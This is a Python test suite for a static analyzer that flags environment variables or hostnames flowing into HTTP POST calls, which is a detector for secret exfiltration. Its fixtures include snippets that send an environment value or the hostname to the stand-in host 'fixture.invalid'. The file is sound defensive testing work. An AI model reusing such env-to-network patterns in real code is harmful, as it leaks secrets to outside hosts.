import importlib.util
import json
import pathlib
import subprocess
import sys
import tempfile
import unittest

SCRIPT = pathlib.Path(__file__).resolve().parents[1] / "pipeline/source_flow.py"
SPEC = importlib.util.spec_from_file_location("source_flow", SCRIPT)
flow = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(flow)


class SourceFlowTests(unittest.TestCase):
    def test_novel_direct_definition_use(self):
        data = (
            '# café\nimport os as h\nimport requests as w\n'
            'a = h.getenv("UNSEEN_SYNTHETIC_FIELD")\n'
            'b = a\nw.post("https://fixture.invalid", data=b)\n'
        ).encode()
        result = flow.inspect_source(data)
        self.assertEqual(result["status"], "supported_subset")
        self.assertEqual(result["runtime_behavior"], "untested")
        lead, = result["leads"]
        self.assertEqual(lead["category"], "environment")
        self.assertEqual(lead["sink_category"], "http_post")
        for field, expected in (
            ("source", b'h.getenv("UNSEEN_SYNTHETIC_FIELD")'),
            ("argument", b"b"),
            ("sink", b'w.post("https://fixture.invalid", data=b)'),
        ):
            span = lead[field]
            self.assertEqual(data[span["offset"]:span["offset"] + span["length"]], expected)
        self.assertEqual(result, flow.inspect_source(data))
        self.assertNotIn("UNSEEN_SYNTHETIC_FIELD", json.dumps(result))

    def test_direct_nested_source_and_dotted_import(self):
        result = flow.inspect_source(
            b'import socket\nimport urllib.request\n'
            b'urllib.request.urlopen("https://fixture.invalid", data=socket.gethostname())\n'
        )
        self.assertEqual(result["status"], "supported_subset")
        self.assertEqual(result["leads"][0]["category"], "hostname")

    def test_comments_and_string_are_not_calls(self):
        result = flow.inspect_source(
            b'# os.getenv and requests.post\n'
            b's = "os.getenv(x); requests.post(y, data=x)"\n'
        )
        self.assertEqual(result["status"], "supported_subset")
        self.assertEqual(result["leads"], [])

    def test_unrelated_source_and_assignment_overwrite(self):
        for code in (
            b'a = os.getenv("A")\nrequests.post("x", data="literal")\n',
            b'a = os.getenv("A")\na = "constant"\nrequests.post("x", data=a)\n',
        ):
            result = flow.inspect_source(b'import os\nimport requests\n' + code)
            self.assertEqual(result["status"], "supported_subset")
            self.assertEqual(result["leads"], [])

    def test_unsupported_prunes_prior_lead(self):
        prelude = b'import os\nimport requests\na = os.getenv("A")\nrequests.post("x", data=a)\n'
        for ending in (b'if True: pass\n', b'requests = "shadow"\nrequests.post("x", data=a)\n',
                       b'def dynamic(): pass\n', b'import unknown_module\n',
                       b'broken = (\n'):
            result = flow.inspect_source(prelude + ending)
            self.assertEqual(result["status"], "unsupported_or_malformed")
            self.assertEqual(result["leads"], [])

    def test_limits(self):
        for data in (b"x" * (flow.MAX_BYTES + 1),
                     b"a=1\n" * 1500,
                     b'import os\nimport requests\na = os.getenv("A")\n' +
                     b'requests.post("x", data=a)\n' * (flow.MAX_FINDINGS + 1)):
            result = flow.inspect_source(data)
            self.assertEqual(result["status"], "limit")
            self.assertEqual(result["leads"], [])

    def test_cli_reads_only_fixture(self):
        with tempfile.TemporaryDirectory() as directory:
            path = pathlib.Path(directory) / "random-name"
            path.write_bytes(b'import os\nimport requests\na=os.getenv("A")\nrequests.post("x", data=a)\n')
            result = subprocess.run([sys.executable, "-B", str(SCRIPT), str(path)],
                                    capture_output=True, timeout=10, check=False)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(len(json.loads(result.stdout)["leads"]), 1)
            path.write_bytes(b"\xff")
            result = subprocess.run([sys.executable, "-B", str(SCRIPT), str(path)],
                                    capture_output=True, timeout=10, check=False)
            self.assertEqual(result.returncode, 1)
            path.write_bytes(b"x" * (flow.MAX_BYTES + 1))
            result = subprocess.run([sys.executable, "-B", str(SCRIPT), str(path)],
                                    capture_output=True, timeout=10, check=False)
            self.assertEqual(result.returncode, 2)
            self.assertFalse(result.stdout)


if __name__ == "__main__":
    unittest.main()
